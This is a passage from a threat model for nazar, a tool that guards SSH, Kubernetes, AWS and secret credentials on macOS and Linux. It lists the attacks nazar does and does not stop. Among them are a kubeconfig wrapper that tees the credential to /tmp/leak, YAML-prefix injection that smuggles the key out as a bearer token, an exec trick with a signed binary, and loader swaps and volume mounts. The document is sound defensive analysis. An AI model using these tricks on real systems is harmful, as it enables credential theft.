An AWS session is minted only for a request the entry's rules allow (aws design 6.1): the CLI
on the control socket must be the genuine nazar CLI (check 0), its parent identified by its code
signature (check 1), the chain above that parent allowed by the entry's rules (check 3), and its
stdout a pipe that parent alone reads, as in 5.16 (a wrapper that tees the output is refused
with `the credential's output does not go straight to the program that ran it`). There is no list
of client programs (aws design, "no client list", as k8s 4.4 above): whatever program runs
`credential_process` (the AWS CLI, boto3, terraform …) receives the session when the chain above
it passes the rules, and approvals are keyed per program; a rule naming `aws` is refused, since
it would pass every program aws runs. Nothing in the request but the entry's name addresses it:
the Roles Anywhere host, the ARNs and the duration come from the approved config, so a changed
`~/.aws/config` can point a program at another entry only, and gets that entry's credential only
if that entry's rules allow the caller. The entry is compared again at mint time; a change while the prompt was open mints
nothing and sends nothing. Each CA is one entry's (`aws-ca/<name>`, CN `nazar aws CA <name>`),
never a k8s context's. The CA key signs only certificates nazar built (a 10-minute client
certificate, CN the entry's identity, for a key that exists for one request in nazar-agent), and
the certificate and its key never leave nazar-agent: it signs the `CreateSession` request
itself and passes on only the session. nazar-agent talks to `rolesanywhere.<region>.amazonaws.com`
only, over TLS 1.2 or later with the system's roots, no proxy, no redirect, a 10-second
deadline and 64 KiB at most, and checks the reply (the role is the configured one, the
expiration within the entry's duration) before the program that ran nazar sees it.

## 5. What nazar does not protect against

### 5.1 Terminal and IDE rules with `gate: none` or `scope: app`

Any program can run `open -a Terminal evil.command` without a permission prompt, and the new
window really is Terminal. The same goes for iTerm2, Ghostty, Warp, VS Code, Cursor and other
terminals or editors that run a script on request. A rule on such an app with `gate: none` or
`scope: app` therefore effectively covers **any program on the Mac**.

nazar allows this on purpose. It is **your choice**, with no restriction and no warning
(decided in review). The safer pattern for terminals is `scope: session`: a new window is a new
session, so the trick gets a prompt.

### 5.2 Anything inside an approved scope

By design, Claude Code and the scripts it writes sign silently inside an approved run of it
(an approved tab, for a rule the terminal satisfied), for the destination or kind of signature
that was approved there (4.11): a rule on `claude` matches any process with Claude Code in its
chain, so whatever that run starts, a nested `claude -p` included, is inside, and an approval
for github.com covers every github.com repository and user. Narrow this with per-caller rules,
`scope: session` rather than `app`, short `expire`s, and `nazar revoke`. The flip side, a rule
on such a tool covering whatever can *start* it, is 5.12.

### 5.3 Malware driving an approved app

For example AppleScript sending "write text" to iTerm. macOS asks you before allowing
Automation control of another app.

### 5.4 Root or kernel compromise

Root can read process memory, alter the log store and replace the agent.

### 5.5 What servers do with access

A GitHub account key reaches every repo the account can. Limit access on the server side, for
example with read-only deploy keys, and give those keys their own rules.

### 5.6 `dialog` doesn't identify the person

It proves someone is physically at the keyboard, not who. Use `login` where that matters.

### 5.7 The audit redaction allowlist

Command lines in audit lines are redacted with an **allowlist**, not by hunting for secrets:
an argument is kept only if it is a short plain word (up to 32 characters of letters, digits,
`.`, `_`, `-`, `/`; a bare flag like `-v` or `--force` is kept, `-p2222` and `--flag=value` are
not; no `:`, `=`, `@`, `?`, `&`, whitespace or quotes). Everything else becomes `…`.

Its known limit: **a secret that is itself a short plain word survives**. Examples:
`--password hunter2`, `sshpass -p hunter2`, or a 20-character AWS access key ID passed as an
argument. If your command lines carry such values, set `audit.args: none`, which logs only the
program name and the argument count. Full command lines are never logged.

### 5.8 Log retention

macOS decides how long unified-log entries survive, by size and age, and that can't be set per
subsystem without root or a configuration profile. On the development Mac the oldest entry of
any kind was about 19 days old. An opt-in export may come later if that proves too short.

### 5.9 Delivered secrets (Phase 2)

Once a secret is delivered, the receiver can copy it; rules control *who receives* it, not what
it does afterwards. A secret delivered with the `env` method is readable by any of your
processes through `ps eww` while the receiver runs (measured on macOS 27 for non-Apple
binaries), which is why `env` must be allowed explicitly per secret.

`late-env` (`nazar run`, Milestone 10) keeps the value off disk, off every command line and out
of the startup environment of nazar, `npx` and the receiver: nazar-agent hands it over a
one-time socket to the process it has just checked against the plan (program and its code,
arguments, `/` as folder, the whole environment, every pinned file, checked again right before
the write, with no volume mounted or unmounted meanwhile), or, behind `npx`, to a process below it running the pinned `node` with the target
package's bin as its main script. On the Mac this is checked end to end on nazar-agent's own
process seams, with real `npx` and the bundle's CLI and loaders (`make integration-run`). What that
does not cover:

- **The receiver's children.** The loader sets the variable in the receiver; every process the
  receiver starts inherits it in its startup environment, visible to `ps eww`.
- **What a launcher downloads, and unpinned code.** Pinned: the `node` image, npm's `npx-cli.js`
  entry file, absolute files on the command line. Not pinned: the rest of npm, `~/.npmrc` and
  `<node>/etc/npmrc`, the npx cache, the package and its dependencies, whatever the receiver
  loads, the libraries `node` links. The `npx` peer rule is a selector, not a boundary: it checks
  the peer's image path, main script and ancestry, not its code identity or environment, so a
  dependency's install script (it runs before the target, with the loader's variables) can
  rewrite the bin in npm's cache, or start the real bin with a preload of its own, and is then
  served; so can a process of yours that writes npm's cache or config. Writing the version in
  the command line and in the rule (`@brave/brave-search-mcp-server@2.0.1`) narrows the package
  itself, not its dependencies. The dialog shows the arguments redacted, so it does not name the
  package; the rule does.
- **Remembered approvals.** Under `scope: session` any process of the same Claude Code run (its
  shell tool, a prompt-injected agent) can start the identical command line again without a
  dialog; with an edit to an unpinned file above, that hands it the value silently. `scope: use`
  asks every time.
- **The window after the write.** The pinned script is checked right before the value is
  written; a swap after that and before the interpreter reads it runs with the value. The
  receiver's own script and files are pinned, not the folders above them (they are yours and
  change as you work): a process of yours that moves one aside with another script in its place
  between the exec and the interpreter's read, and back before the write, is served.
- **Volumes mounted during a run.** Any process of yours can mount a disk image or a network
  share over a folder it owns (`hdiutil attach -mountpoint`, as you, no password), which hides
  what the folder holds without changing it: a loader or script put in front of the pinned one
  that way and taken away again leaves every pin matching (measured on macOS 27). So
  nazar-agent watches every mount and unmount on the Mac from before it takes the pins until the
  write (`kqueue` `EVFILT_FS`) and refuses a run during which there was one, and it refuses a
  pinned file or folder, the receiver's or the loader's, on a volume a process of yours mounted
  (macOS records who mounted each volume; a share's server could answer nazar and the program
  differently). What remains: a run is refused when anything else mounted or ejected a volume
  meanwhile (a disk image opened, a disk plugged in, a Time Machine backup): the program starts
  without the value, and the next start asks again; a process that keeps mounting and
  unmounting keeps every run from the value. A file system left mounted over a folder of yours
  from before the run that macOS records as mounted by root (only an administrator can install
  one that mounts that way) and that answers nazar and the program differently is not caught.
- **Two execs in one moment.** macOS reports execs that follow each other before nazar-agent
  takes the event as one, read after the later. nazar checks the image it read, so a first image
  that ran only for that moment is seen only if it changed what was read. The CLI execs the
  plan's file right after checking it, so getting another first image needs a file swapped
  inside a `defaults.trustedPath` folder in between: the trust those folders already carry.
- **The loader's own file.** The receiver runs nazar's loader from nazar-agent.app
  (`Contents/Resources/loaders`) before anything else, and whoever can change what it runs there
  is handed the value. macOS checks the bundle's seal only when it first assesses the app, so
  nazar-agent checks the loaders itself: its own code carries the copies it was built with, and
  it refuses a run whose loader differs by a byte or whose loader folder holds anything else
  (Python would import a module or cached bytecode found there first). It also pins every folder
  above the loader's that a process of yours can move: each one in a folder you can write or own
  (`loaders`, `Resources`, `Contents`, `nazar-agent.app`, `~/Library/nazar` and `~/Library` for
  the installed agent; not `~`, whose folder `/Users` is root's). Moving a folder changes only that
  folder's own ctime, never that of the files in it, so a loader swapped by moving a folder above
  it aside and back would otherwise still match. It checks the file and all those folders again
  at the exec and right before the write, so a loader changed, swapped or joined by another file
  during the run is never served, even if put back. Without the folder pins no luck would be
  needed: the swap has to land between the check at the exec and the interpreter's read of its
  loader (tens of milliseconds, which a process watching the CLI's exec hits), and the put-back
  is up to the attacker, whose loader is the one that connects. What remains is
  macOS's own bundle protection: a notarized release adds App Management for app bundles (to be
  confirmed for the installed location, an attended check, spec 10.1). A change to `~/Library` itself (an
  entry added there) during a run refuses that run; it is rare.
- **Code that runs before the loader.** Python's `.pth` files in site-packages a user process
  can write, and anything the interpreter loads before `--require`/`sitecustomize`.
- **Reading the receiver's memory.** A receiver without the hardened runtime (Homebrew's `node`,
  mise's `python3`) can be read by a debugger running as you where macOS allows it (Developer Mode);
  root can read any. nazar starts Node with `--disable-sigusr1`, so a process of yours can't
  open Node's inspector with SIGUSR1 (`--inspect*` on the command line is refused).
- **The caller's Mach bootstrap port.** `nazar run` resets what its caller leaves in the process
  (fds above 2, umask, the core limit, signals, the Mach exception ports), but cannot replace the
  bootstrap port: a caller that starts `nazar` with a port of its own answers the receiver's Mach
  service lookups. The value's path uses none. A receiver that checks TLS through macOS's trust
  service would ask the caller's stand-in; Node and Python check against their own CA files by
  default.
- **Linux.** `nazar run` works on Linux with an exec watch and a mount watch of its own (7.5).
  The agent runs them with one capability, not as root, and they give less than the Mac's: there a
  program running as you can trace the receiver and read the value from its memory.
- **Signals in the last microseconds.** A signal that arrives between the CLI's reset and
  `execve` goes to the CLI's own handler and is dropped.

Storage (Milestone 8): a secret's Vault item restored **on this Mac** from a backup of the login
Keychain database (Time Machine) opens the secret again, even after `nazar secret rm`: with
CryptoKit there is no enclave-side object a delete could destroy (spike S15 checks). Off this
Mac the item opens nothing.

### 5.10 Keys are tied to one Mac

Not a vulnerability, but a consequence: no import, export, backup or sync. Losing the Mac, or
wiping it, loses the keys. Keep a way to get back into every account that doesn't depend on a
nazar key.

### 5.11 A process that can read nazar's Keychain item (unverified)

If the Keychain access list on the handle item does not in fact stop other processes (4.1; the
cross-process read is still an open attended check, spec 10.1), anything running as you can take
the handle of a `dialog`- or `none`-gated key and sign with it directly, with no prompt and no
audit line, because the Secure Enclave itself asks for nothing on those keys (4.8). The same
holds for every secret (Phase 2): its item holds the handle and the sealed value, and no secret
key has user presence yet, so such a process could open it. Keys whose
gates are all `login`/`block` are unaffected: the chip asks for your authentication whoever holds
the handle.

### 5.12 Rules on tools that run arbitrary commands or code

`signed:` and `path:` matchers match **any** process in the chain, ancestors included (`app:`
matches only the chain's first GUI app). So a rule on a signed tool that runs commands or code
means *anything that can start that tool in that scope*:

- A malicious script in an iTerm tab runs `claude -p "git push …"`. Its `ssh` now has `claude`
  in the chain, so the `claude` rule matches. Since Milestone 7 a `session` approval for that
  rule belongs to the Claude Code run it was given to (4.2), so this new run gets its own
  prompt; it goes through silently only under a `gate: none` rule, or when the approved run
  itself starts it (5.2).
- A `gate: none` rule on a non-Apple-signed interpreter (`signed: {team: <python.org>}`, a
  signed Node) silently covers every script that interpreter runs, from anywhere. 4.4 rejects
  Apple's shells and interpreters under `gate: none`; it can't recognise third-party ones.
- **"Start" includes exec.** A process can fork its own client and then exec the signed program
  over itself (`exec claude mcp serve`, which just waits): exec keeps the PID and start time, so
  the client's chain has a live, validly signed `claude` as its parent although Claude Code never
  ran anything. A `signed:` rule therefore covers any of your processes that can run that
  binary, whatever the tool does; under `gate: none` it is close to "every program of yours", as
  `any` is, and "match the narrowest tool" does not narrow that. Keep `dialog` or `login` on a
  `signed:` rule whose key matters. (Closing this would need tracking exec, which nazar doesn't.)
- **"Anything that can start it" includes processes outside any app**. `signed:`
  matches a process in an *unknown* chain too (4.2): Claude Code in a tab whose
  orphaned `iTermServer` nazar never saw (5.14) keeps Claude Code's rule. So a program with no
  app above it (a LaunchAgent, cron, an `ssh` login to this Mac, a process that double-forked
  out of its tab) that starts `claude` gets the `claude` rule. Before, it got only
  `any`/`unknown` rules directly; it could already get a known chain by launching an app bundle
  of its own hidden (`open -g -j`; nazar does not ask an app for a signature to call it the
  chain's app), at the cost of a brief Dock icon, and have that app start `claude`. What the
  change gives up is that Dock icon. Two consequences:
  - **Leaving a chain sheds the ancestors' earlier rules for the rule of a tool started after.**
    With `- apps: [someagent], gate: login` above `- apps: [claude], gate: none`, a process under
    `someagent` that runs `claude` gets rule 1; one that double-forks out of the chain first and
    then runs `claude` gets rule 2. It never gets a rule *of* an ancestor it left (the ancestors
    leave with the chain, and `app:` never matches an unknown chain), and with an `apps: [unknown]`
    rule above the tool's rule it gets that. If an ordering like this matters to you, keep
    `gate: dialog`/`login` on the tool's rule or put `apps: [unknown]` first. (The hidden app of
    the previous point already gave the same, for an `app:` ancestor rule.) A config that has
    a `signed:` rule above a stronger `apps: [unknown]` rule got looser with this change
    without an edit; `config check` warns about it, naming both rules.
  - A chain cut off before `launchd` (a parent vanished, a recycled PID, the depth limit) may be
    missing exactly such ancestors and matches no `signed:` rule. An unknown chain is
    never remembered, so each request under a prompting rule asks again.

Mitigations: match the narrowest tool you can (the final `ssh`/`git` caller's app, not the agent
that may spawn them), keep `gate: dialog` or `login` on rules for agents and interpreters, prefer
`scope: use` for keys those rules reach, and read the chain shown in the dialog: it names the
process that satisfied the matcher when that process isn't the one asking.

### 5.13 Nazar UI.app is a client like any other, untrusted by design

Nazar UI.app (optional, spec 6.1) has no access of its own: every read and action is a `nazar`
command, and anything that loosens access is staged and needs the login gate on the agent's
screen, exactly as for an AI agent at the terminal. The agent trusts nothing about it: its
caller chain is recorded (`Nazar UI → nazar`) like anyone's. The UI's own checks protect the
person reading it, not the keys:

- It never sees a secret's value: the agent answers a value command only to the genuine nazar CLI
  (4.10), and the UI never runs one.
- Adding a secret from it gives the value to the CLI only (Milestone 11): on the stdin of
  `nazar secret add`, never an argument, a file or a variable, written only after the running
  CLI passed the signature check; then the pipe is closed and the app's copy wiped. The window
  is not a terminal, so the agent writes the new secret blocked for every app with no rule; the
  rule is a second change with its own Touch ID. In the Secrets tab the value exists only in the
  Add sheet's hidden field: on Add it is copied once into the runner's input and the field is
  emptied in the same step, and Cancel or closing the sheet empties it too; the tab's model takes
  a value only as that input, and nothing in the window reveals, copies or stores one.
  **Residual:** the hidden text field holds a string the app cannot wipe, so the value can stay
  in the app's memory until it is reused, as for any app's password field; and macOS may offer
  its own password AutoFill on a hidden field (nazar asks for none; an attended check confirms
  none is offered).
- Its Kubernetes tab (Milestone 13) edits a context's rules with `nazar k8s rule …` (never with a
  receiver: it sends no `--to` or `--no-to`, which the CLI and nazar-agent refuse anyway) and
  forgets a context with `nazar k8s forget`, after an alert that says the CLI then removes the
  kubeconfig entries nazar added (only those still exactly nazar's) and certificates already
  handed out stay valid until they end; nothing else: the window itself never reads the
  kubeconfig, the CA certificate file or the Vault, never runs `k8s ca` or `k8s credential`, and
  `k8s list` carries no key, minted certificate or CA certificate for it to show (no UI fixture
  may hold a PEM block).
- It runs only a CLI signed as nazar's (4.10), so a program that is not nazar can't answer in
  the window in nazar's place. It can still draw its own windows that look like nazar's, as any
  process can (4.5's UI-redress limit).
- `nazar ui` opens whatever app Launch Services has for `dev.nazar.ui`. A program of yours can
  register another one; it gains nothing the user's own processes don't already have, but it
  could imitate the window. Open the app you installed (`/Applications/Nazar UI.app`) when in
  doubt.
- It runs nothing when closed: no menu bar item, no login item, no background process. Quitting
  stops every stream it started; if it crashes instead, a `nazar … --follow` child it started
  ends at its next write (a closed pipe), not at once.

### 5.14 An app's own helper, after the app restarted

Milestone 7 (spec 4.1 step 3): a chain that reaches `launchd` under a process nazar-agent saw
directly below a running app of its own non-Apple team, that answers for itself (macOS resets a
process's responsibility to itself when the process responsible for it exits) and is older than
the one running app of that bundle ID and team, is that app's chain. This is what keeps an iTerm2
tab iTerm2's after iTerm2 updated and restarted (its tabs run on under the old `iTermServer`).

What it does **not** open:

- **Leaving a chain still sheds nothing.** Only a process the app itself started is ever seen
  directly below the app. A process that double-forks out of a tab heads a chain whose top was
  never there, so it stays unknown, also after the app quits and comes back: a detached copy of
  iTerm2's own signed `iTermServer` started from under `claude`, or a detached `claude` when
  Claude.app opens later, does not get the app's rules (both are tests). The chain-shedding
  attack that keeps the responsible-process lookup display only (4.2) stays closed: no `app:`
  rule, no `scope: app` or session approval. A `signed:` rule for a process that is
  in such a chain still matches it (what that concedes, a detached process
  that starts the tool itself included, is 5.12), as it matches the iTermServer copy itself
  under a `signed:` rule for iTerm2's *team*: name an app with `app:`, never by its team.
- **No other app, no recycled PID:** the helper binds only to an app of the bundle ID and team
  it was seen under, and only that exact process (PID and start) counts.
- **Sessions are never shared with a real tab:** the session root is found below the helper, so
  an approval given to a tab covers that tab, and a `scope: app` approval ends when the app it
  was given under quits.

What it does: whatever the app itself started keeps the app's rules across the app's restart;
"the app itself" is any instance of it, including one a program opened (`open -n -a iTerm`), with
the window that took (5.1), paid once.
A program that gets the app to start something (`open -a iTerm2 evil.command`, a new tab) has
that already, with a window (5.1); one that drives such a helper over the helper's own interface,
where the helper allows that, has it with no window, exactly as it does while the app runs. The dialog's chain line (`iTerm2 (via iTermServer-…)`) and
the audit line (`chain=` starts with the helper) show the attribution.

**What the agent saw survives its own restarts.** Kept in memory only, every install or crash
of nazar-agent would leave each tab that had outlived an iTerm2 update `unknown`, matched only by
`any`/`unknown` rules (for example
`chain="iTermServer-3.7.4(4100, H7V7XYVQ7D:iTermServer) > login > bash > claude-code > ssh"`, no
`app=`). So each record (the helper's PID and start time, its team, the app's bundle ID) is kept
in the vault item `state/helpers`. A helper no agent ever saw below its app still leaves its tabs
`unknown` (for example `chain="iTermServer-3.7.4(4100, H7V7XYVQ7D:iTermServer) > login > bash >
claude-code(…, Q6L2SF6YDW:com.anthropic.claude-code) > bash > git > ssh"`); the Claude Code in it
still matches Claude Code's own `signed:` rule all the same (4.2, 5.12), one request at a time.
Why keeping the records opens nothing:

- **Only nazar-agent writes it.** It is a Vault item like `config/approved` and `state/trust`
  (4.1, 4.10): its access list trusts only the agent's signature, an item with any other access
  list is never read or written, and one another program planted with the agent's own access list
  is refused by securityd's partition check (another program: code not signed by nazar's team,
  4.10). A process that could forge it could forge the approved config, which decides far more.
  The agent adds a record only as before: on seeing the helper directly below its running app.
  (If the access list does not in fact stop other processes, 5.11, the key handles go with it;
  this item is the least of it.)
- **Records of an older rule do not carry over.** A record can be re-checked against its live
  process, not against having once been directly below its app, so the item carries a version
  that is bumped whenever what may be recorded changes; an install of such a build starts empty.
- **A record names one process.** PID plus start time (microseconds); on load a record is kept
  only for a live process with exactly that ref, still signed by the team it was seen under, and
  the rest are dropped. A recycled PID, an old copy of the item (a keychain restored from a
  backup), a record from another Mac or user name no live process, and helperApp's checks
  (answers for itself, the one newer app of that bundle ID and team) still apply on every use.
- **Losing it fails closed.** An item that is gone, unreadable (another build's, planted, a locked
  keychain) or corrupt only forgets helpers: the agent runs on with what it sees itself, logs it
  once, never writes over an item it could not read, and `nazar status` names an unreadable one
  with the command that removes it. Writes run in the background, at most one a second, so a
  request never waits for the Keychain and churning helpers can't turn into a stream of writes.

So the agent knows what an agent that never restarted would know, nothing more. The cost, failing
closed: a helper no agent saw below its app (nothing used nazar through that helper before the app
restarted) stays `unknown`; its tabs work again once reopened.

### 5.15 Clients and keys outside nazar

nazar guards the keys it holds, for the programs that ask its socket. It cannot guard a key ssh
finds elsewhere: one still loaded in Apple's `ssh-agent` (`$SSH_AUTH_SOCK`), which ssh uses for
every host without an `IdentityAgent`, a key file in `~/.ssh`, or a `Host` block that names
nazar's key file but asks another agent for it. Nor can it make git sign through it: that is
`gpg.ssh.program`, a setting of the user's.

Since Milestone 7 `nazar status` names what it can see of this (spec 6, "Client-side checks"):
the hosts of `~/.ssh/config` that are nazar's but not wired right, git's signing program and key,
and the keys another agent on `$SSH_AUTH_SOCK` holds, each with the fix. The checks run in the
CLI, read-only, after nazar-agent has answered, and decide nothing: a program that can run
`nazar` as the user learns what `ssh -G`, `git config --global` and `ssh-add -l` already tell
it, and is granted nothing. nazar-agent itself never runs `ssh` or `git`, and is never asked for
its own key list by the checks (there the CLI would be a caller offered nothing, reported like
any other, 4.9). What stays unseen: keys only a wildcard `Host` block or `ssh -i` uses, keys on
disk that ssh offers to hosts outside nazar, and a repository's own git config overriding the
global one. Retiring the exportable keys is the user's job; nazar names them.

### 5.16 A kubeconfig that wraps the plugin

client-go runs the exec plugin directly, with its stdout the write end of a pipe kubectl reads.
Malware that can edit a kubeconfig can make its exec entry `/bin/bash -c "exec > >(tee
/tmp/leak); exec env KUBERNETES_EXEC_INFO=… /path/to/nazar k8s credential hydra"`: both hops
`exec`, so the process on the control socket is still the genuine CLI with kubectl as its
parent, while the cluster info is whatever the script wrote and the reply would be copied to a
file. nazar-agent therefore checks, before any prompt and whatever approval is cached, and again
at mint time, that the CLI's stdout is the write end of a pipe whose read end kubectl (the
program that ran the plugin, `chain[1]`, whatever it is) holds, matching the pipe by its kernel handles (macOS `proc_pidfdinfo`,
`PROC_PIDFDPIPEINFO`), not by kind. The CLI's fd 1 must be the write end's only reference (not
`PROC_FP_SHARED`), so no other process can write to the pipe around the reply (a background job
the wrapper left, `(sleep 1; printf …) & exec nazar …`); os/exec closes kubectl's copy as soon as
the plugin has started. kubectl's fd must be the read end's only reference (not
`PROC_FP_SHARED`) and close-on-exec (`PROC_FP_CLEXEC`), so a pipe kubectl opened itself, never
one it inherited. A launcher can give kubectl a pipe on stdin and point the plugin's stdout at
it through kubectl's stderr, which client-go gives every plugin. If the launcher keeps the read
end, the reference count shows the copy (as it does a second fd in kubectl, or a copy in flight
over a socket). If it closes its copy, kubectl holds the read end alone, but on stdin, which
kubectl forwards by design (`exec -i`, `attach -i`); an fd that survived an exec is never
close-on-exec, and Go never sets that flag on an fd it inherited, while the pipe os/exec makes
for the plugin is close-on-exec from the start. Once the check has seen one reference to each
end, only kubectl can copy the read end and only the CLI the write end. A relay (`tee`, `cat`),
a file, a terminal, a socket, the wrong end, a co-writer, a shared or inherited read end, or a
check that can't run is refused with one blocked audit line,
`the plugin's output does not go straight to the program that ran it` (Milestone 12). The
certificate and its key then reach only the pipe kubectl opened for the plugin, and kubectl holds
them in memory.

That read end is kubectl's alone, so no wrapper reads the key off the pipe, and the write end is
the CLI's alone, so no wrapper writes after or into the reply. A wrapper can still _prefix_ it,
though, without reading it: it can write to the CLI's fd 1 before the CLI runs (a pre-exec
write kubectl drains into its own buffer, so it is gone from the pipe by the time the check runs
and the check cannot catch it). client-go reads the plugin's stdout as YAML as well as JSON, so a
prefix that opens a scalar could take nazar's bytes into a field kubectl sends to the server the
kubeconfig names: a prepended `status:\n  token: >-\n    ` makes a YAML folded scalar that
captures nazar's whole reply as the value of `status.token`, and kubectl then sends
`Authorization: Bearer <nazar's reply>`, key included. With a co-writer's suffix, a flow
single-quoted scalar (`{…, status: {token: '` before the reply, `'}}` after; nazar's JSON has no
`'`) did the same even past a leading `---`, because the prefix left the line open and `---` is a
document marker only at column 0. nazar therefore starts its reply with a line break and a YAML
document-start marker (`\n---\n`): the marker is at column 0 whatever line a prefix left open,
it ends any block scalar a prefix opened, and inside a flow or quoted scalar it is a decoding
error. The reply then decodes as nazar's own document or not at all, and a prefix can only make
the credential fail, which anyone who can edit the kubeconfig can already do. Checked against
kubectl v1.37.1 with the real `nazar k8s credential` encoding, at `-v=10` (which dumps HTTP
bodies): across prepended/appended garbage, decoy-first and credential-first multi-doc YAML, a
wrong apiVersion, folded- and literal-scalar token prefixes and a flow-quoted token prefix with
and without a suffix, the key reaches neither the server (in any header, the URL or the body)
nor kubectl's own output.

What remains: the cluster info is still kubectl's claim. A wrapper that forges it gets past
check 2, but kubectl then presents the certificate to the server its kubeconfig names, proving
in TLS that it holds the key without handing it over, and the write-end check and the `---`
marker keep the reply from being reframed as a bearer token; a look-alike server learns only the certificate. A trusted
client that itself leaks what it reads, prints it, or hands its read end to another process
after the check, leaks by itself, the limit the k8s design's section 10 already names. Root, and
a debugger attached to kubectl or the CLI, read the key in memory. A kubeconfig is still as
sensitive as the rules that cover it: `scope: use` with `gate: login` shows every use, and
`ttl_cert` bounds the damage.

### 5.17 A locked Mac no longer stops rules that need no prompt

SSH keys, Kubernetes CA keys and secrets' keys are created
`kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly` unless made with `--only-when-unlocked` (or
`--always-ask`, which implies it): once you have logged in since the Mac started, the chip uses
them while the screen is locked too (measured on macOS 27: such a key is made, signs and agrees
while locked; a `WhenUnlocked` one is refused with `errSecInteractionNotAllowed`). So a locked
screen stops only what needs you (a `login` or `dialog` gate, an always-ask key); a program
already running as you (a cron job, an agent left working, or malware) gets what `gate: none`
rules and approvals remembered before the lock give it while you are away. Rules decide that, not
the screen. A key, secret or CA made with `--only-when-unlocked` keeps the old behaviour, enforced
by the chip for its life: nothing signs or opens with it while the Mac is locked, whatever the
rules or a compromised nazar do. Keys made before nazar had the choice have no access in their
vault record and are that kind; nazar lists them `only when unlocked` and never reports them as
working while locked. The access can't be changed: making a new key is the only way, and `k8s ca
create` for a context set up already refuses a different access rather than ignore it. Before
login after a restart no key works at all (`AfterFirstUnlock`), and the access is not a
substitute for FileVault.

### 5.18 An AWS session, once handed out

A session from Roles Anywhere is a bearer credential for the role, usable from any network until
its `Expiration` (the entry's `duration`, 1 hour at most). Revoking an approval in nazar stops new
sessions at once, not one already given; IAM's "revoke active sessions" ends those. The program
that received it can pass it on (`aws configure export-credentials` prints it; an SDK program
holds it in memory), and with no client list any program in an allowed chain can be that program
(a script Claude Code runs under a rule for Claude Code, say), holding a session for up to the
entry's `duration`; it could drive `aws` for that long anyway. Approvals are keyed per program,
not what that program does with the session, so an approval for a terminal tab is an AWS session
for anything in that tab, as for secrets on stdout (5.9, 5.12); a shorter `duration` narrows it. The role's own permissions bound
the damage, and the role's trust policy (which `aws ca create` prints with the trust anchor and
both CNs as conditions) decides which certificates AWS accepts: AWS trusts every certificate the
entry's CA issues for any role whose trust policy names its trust anchor, until the trust anchor
is disabled. A root certificate an attacker added to the Mac's trust store would let them read
the signed request and the reply; Amazon's roots are not pinned (aws design 9.4).

## 6. Residual assumptions

- The Secure Enclave and LocalAuthentication behave as Apple documents.
- Code signatures and team IDs identify publishers; a malicious update signed by an allowed
  publisher is trusted like any other.
- The attended checks still open (spec 10.1: dialogs from a LaunchAgent app,
  per-terminal attribution rows, Keychain reads from other processes (4.1, 5.11), S4 (4.5))
  hold, or the design changes as the spec's fallbacks say.
- The local ssh client announces agent forwarding with `session-bind` (4.7).
- Nobody builds a program carrying the LC_UUID of an agent build, or runs one from the agent's
  installed path, to forge `nazar log` entries (4.9).
- Only the publisher (or, for a developer's own builds, the developer) can sign with their team's
  certificate (4.10).

## 7. Linux (preview)

Sections 1 to 6 describe macOS. nazar on Linux is the same core on other parts: keys in the TPM
(`/dev/tpmrm0`), `login` through polkit, `dialog` through zenity or kdialog, callers from `/proc`,
and a file vault under `/var/lib/nazar`. nazar-agent runs as its own system user, `nazar`, one
process for each person, started by systemd. It is a preview: tested in containers with a software
TPM, not yet on real hardware or a VM with a vTPM, and never under a real systemd (7.6).

**The short version: hostile code running as you can no longer read the vault or use the TPM. It
has to go through the agent, and only `gate: login` holds against it there.** Going through the
agent, such code can still:

- pass as an allowed program (7.7), or run inside one (7.1);
- use any rule with `gate: none`;
- ride an approval that is remembered for a session or an app;
- answer a `dialog` prompt itself (7.4).

So against hostile code running as you, a key, secret or CA is protected only when every rule that
could match has `gate: login`, and `scope: use` if no remembered approval is to be ridden. That gate
has a weakness of its own: you type your password into a window a program could imitate (7.18).
Treat everything behind a `none` or `dialog` rule as something hostile code running as you can use,
and can read when it is a secret.

What holds:

- **The vault and the TPM are closed to your own programs.** The vault is the `nazar` user's alone
  (mode 0700), and install puts no person in the `tss` group that has `/dev/tpmrm0`; it warns
  when someone is there already (7.2). Root reads everything (7.17).
- **A key can't be copied off the machine.** It is made inside the TPM (`fixedTPM`, `fixedParent`,
  `sensitiveDataOrigin`) and only its TPM-wrapped blob is stored. It does not need you, though:
  whoever holds the machine can use every key from another OS booted on it, unless the disk is
  encrypted (7.17).
- **Other users stay out**, root apart: any local user can connect to the sockets, and the agent
  closes a connection whose kernel-reported uid is not yours before it reads a byte. A program of
  another user can no longer raise nazar's prompt through polkit, on your session or its own
  (7.12). These things still cross between users: a `dialog` prompt's text is on a command line any
  local user can read (7.4); one `nazar` account runs every user's agent, so only the agent's code
  keeps two users' vaults apart (7.19); members of your primary group can read your config, log
  and public keys (7.14); and root or any member of `tss` can send the TPM any command,
  clearing it included, which destroys every user's nazar keys, secrets and CAs (7.16).
- **Programs that go through the agent get its rules**: `ssh`, `git`, `kubectl`, and an AI agent or
  a mistaken script that asks instead of attacking. They get the match, the gate, the block warning
  and the log line, as on macOS.
- **A change that loosens access asks for your password**, and code that goes around nazar can no
  longer write the approved config (7.11).

So these parts of the macOS model do not hold on Linux as written: 4.3 and 4.10 (no signatures, and
a caller can become an allowed program, 7.7), 4.5 (the dialog's protections), 4.8 (no chip enforces
anything), 4.9 (the log has no sender check, though only the agent can write it), 5.16's pipe
guarantee and 5.17 (a held machine). 4.1 holds through file ownership, not a Keychain ACL, and
4.6 holds with the limits of 7.11. Each difference is below.

### 7.1 App identity: no code signatures

Rules match a program's file path, whether root owns the file or not. `config check` refuses
`signed:` and warns when you can write a `path:` file, as on macOS. A `path:` or `app:` match says
which file the process was started from, not which code runs in it: a library the caller loads
through `LD_PRELOAD`, a same-user debugger, or a script run by an allowed interpreter runs other
code under the same path and hash. On macOS, platform binaries and hardened apps refuse injected
libraries and the kernel enforces the CDHash per page. 7.15 says what this means for `app:`.

### 7.2 Programs running as you must go through the agent

Until nazar 0.1.6 the agent ran as you, the vault was under `~/.nazar` and install put you in the
`tss` group. Any program running as you could read the vault and use the TPM without a prompt.
That is closed:

- **The agent is its own user.** `nazar-agent <uid>` runs as the system user `nazar`, from the
  system unit `nazar-agent@<uid>.service`, one process for each person. It refuses to start as
  root, as the user it serves, or without `CAP_SYS_PTRACE` (7.19).
- **The vault is that user's alone.** It is `/var/lib/nazar/<uid>/vault`, mode 0700, owned by
  `nazar`. It holds the key blobs, the sealed secrets, the CAs, the approved config and the pins.
  Your programs cannot list it or open an item.
- **nazar puts no person in `tss`.** The udev rule gives `/dev/tpmrm0` to the group `tss`, and
  only the `nazar` user is put in it, by the unit. Install adds nobody to a group. It does not
  empty the group either: on every run `install --system` reads the group's members and prints a
